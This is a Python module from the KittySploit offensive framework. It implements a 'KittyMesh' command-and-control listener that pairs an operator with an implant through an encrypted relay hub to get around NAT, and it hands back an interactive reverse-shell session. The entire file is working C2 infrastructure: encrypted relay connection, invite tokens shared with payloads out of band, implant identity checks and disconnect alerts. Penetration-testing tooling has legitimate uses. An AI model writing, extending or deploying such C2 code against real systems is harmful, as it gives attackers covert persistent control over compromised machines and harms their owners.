#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
KittyMesh listener (operator) — NAT-friendly C2 via KittyRelay hub.

Hub stays standalone stdlib kittyrelay (self-host or future KittyRelay Cloud).
Agents use payloads/singles/cmd/*/python_kitty_mesh or a ks1… mesh_token.
"""

from kittysploit import *

import socket

from lib.relay.client import connect_agent, connect_operator
from lib.relay.kittymesh import encode_mesh_token, resolve_mesh_settings


class Module(Listener):

    __info__ = {
        "name": "KittyMesh Relay Listener",
        "description": (
            "Operator listener over KittyRelay (KSRL v2 E2E). "
            "Share a compact ks1… token with the implant OOB, or use KittyRelay Cloud "
            "when configured (tailnet kittynet configure). Hub: kittyrelay — no framework required."
        ),
        "author": "KittySploit Team",
        "version": "1.0.0",
        "handler": Handler.REVERSE,
        "session_type": SessionType.SHELL,
        "references": [
            "https://github.com/SIA-IOTechnology/Kittysploit-framework",
        ],
        "tags": ["relay", "mesh", "nat", "kittyrelay"],
    }

    role = OptChoice(
        "operator",
        "operator = wait for agent; agent = local pairing smoke test",
        True,
        choices=["operator", "agent"],
    )
    mesh_token = OptString(
        "",
        "Optional ks1… token (overrides relay_host/port/token/psk when set)",
        False,
    )
    use_saas = OptBool(
        False,
        "Resolve relay_host/port from KittyNet API (KittyRelay Cloud tenant)",
        False,
    )
    relay_host = OptString("127.0.0.1", "KittyRelay hub hostname or IP", False)
    relay_port = OptPort(9000, "KittyRelay hub port", False)
    relay_token = OptString("", "Room token (auto-generated when empty)", False, True)
    relay_psk = OptString("", "E2E pre-shared key (must match payload)", False, True)
    encrypt = OptBool(True, "E2E encrypt relay stream (ChaCha20-Poly1305)", False, True)
    keepalive_interval = OptInteger(
        30,
        "Encrypted keepalive interval in seconds (0=off)",
        False,
        True,
    )
    print_mesh_token = OptBool(
        True,
        "Print ks1… invite token for payload / OOB copy (operator role)",
        False,
    )
    mesh_token_include_psk = OptBool(
        False,
        "Include relay_psk in printed ks1… token (lab only)",
        False,
        True,
    )
    alert_on_disconnect = OptBool(True, "Alert when relay agent disconnects", False, True)

    def _settings(self):
        return resolve_mesh_settings(
            mesh_token=str(self.mesh_token or ""),
            use_saas=bool(self.use_saas),
            relay_host=str(self.relay_host or "127.0.0.1"),
            relay_port=int(self.relay_port or 9000),
            relay_token=str(self.relay_token or ""),
            relay_psk=str(self.relay_psk or ""),
            encrypt=bool(self.encrypt),
            keepalive_interval=int(self.keepalive_interval or 0),
        )  # (settings, warning, cloud_api_key)

    def run(self):
        role = str(self.role).lower()
        if role == "operator":
            return self._run_operator()
        if role == "agent":
            return self._run_agent_test()
        print_error(f"Unknown role: {role}")
        return False

    def _print_invite(self, settings) -> None:
        if not bool(self.print_mesh_token):
            return
        token = encode_mesh_token(
            settings,
            include_psk=bool(self.mesh_token_include_psk),
        )
        print_success("KittyMesh invite token (OOB → payload mesh_token):")
        print_info(token)
        if not bool(self.mesh_token_include_psk) and settings.relay_psk:
            print_info("relay_psk omitted from token — set it separately on the payload")

    def _run_operator(self):
        settings, warning, cloud_key = self._settings()
        if warning:
            print_warning(warning)

        keepalive = settings.keepalive_interval
        encrypt = settings.encrypt

        try:
            print_info("Hub: kittyrelay --host 0.0.0.0 --port <port>  (or KittyRelay Cloud)")
            print_status(
                f"Connecting to relay {settings.relay_host}:{settings.relay_port} "
                f"(room: {settings.relay_token})"
            )
            if settings.saas_endpoint:
                print_status("Relay endpoint source: KittyNet / KittyRelay Cloud")
            if encrypt:
                print_status("E2E encryption enabled (KSRL v2 / KSF1)")
            self._print_invite(settings)
            print_status("Waiting for agent on the same room…")

            client_sock = connect_operator(
                settings.relay_host,
                settings.relay_port,
                settings.relay_token,
                timeout=120.0,
                encrypt=encrypt,
                psk=settings.relay_psk,
                keepalive_interval=float(keepalive),
                keepalive_timeout=max(90.0, keepalive * 3 if keepalive > 0 else 90.0),
                cloud_api_key=cloud_key,
                on_disconnect=lambda: self._disconnect_alert(settings.relay_token),
            )

            pub = str(getattr(self, "session_implant_public_key", "") or "").strip()
            implant_id = settings.relay_token
            if pub:
                try:
                    from core.framework.connection_watchdog import read_identity_hello

                    verified_id, client_sock = read_identity_hello(client_sock, pub, timeout=3.0)
                    if verified_id:
                        implant_id = verified_id
                        print_success(f"Verified implant identity: {implant_id}")
                    else:
                        print_warning("No KSID hello received from agent")
                except Exception as exc:
                    print_warning(f"Implant identity verification failed: {exc}")

            peer = client_sock.getpeername()
            print_success(f"Paired with agent via KittyMesh ({peer[0]}:{peer[1]})")
            return (
                client_sock,
                settings.relay_host,
                settings.relay_port,
                {
                    "connection_type": "kitty_mesh",
                    "protocol": "tcp",
                    "relay_token": settings.relay_token,
                    "mesh_token": encode_mesh_token(settings, include_psk=False),
                    "implant_id": implant_id,
                    "relay_endpoint": f"{settings.relay_host}:{settings.relay_port}",
                    "relay_encrypted": encrypt,
                    "pty_mode": True,
                },
            )
        except socket.timeout:
            print_warning("Timed out waiting for agent on KittyMesh relay")
            return None
        except OSError as exc:
            if not self.stop_flag.is_set():
                print_error(f"KittyMesh operator error: {exc}")
            return None

    def _disconnect_alert(self, token: str) -> None:
        if not bool(self.alert_on_disconnect):
            return
        print_warning(f"KittyMesh agent disconnected (room: {token})")

    def _run_agent_test(self):
        settings, warning, cloud_key = self._settings()
        if warning:
            print_warning(warning)
        try:
            sock = connect_agent(
                settings.relay_host,
                settings.relay_port,
                settings.relay_token,
                encrypt=settings.encrypt,
                psk=settings.relay_psk,
                keepalive_interval=float(settings.keepalive_interval),
            )
            print_success(
                f"Agent registered on KittyMesh room '{settings.relay_token}' (test mode)"
            )
            print_info("Use role=operator on another console to complete pairing")
            sock.settimeout(1.0)
            try:
                while not self.stop_flag.is_set():
                    data = sock.recv(4096)
                    if not data:
                        break
                    sock.sendall(data)
            except socket.timeout:
                return None
            return False
        except OSError as exc:
            print_error(f"KittyMesh agent test error: {exc}")
            return False

    def shutdown(self):
        pass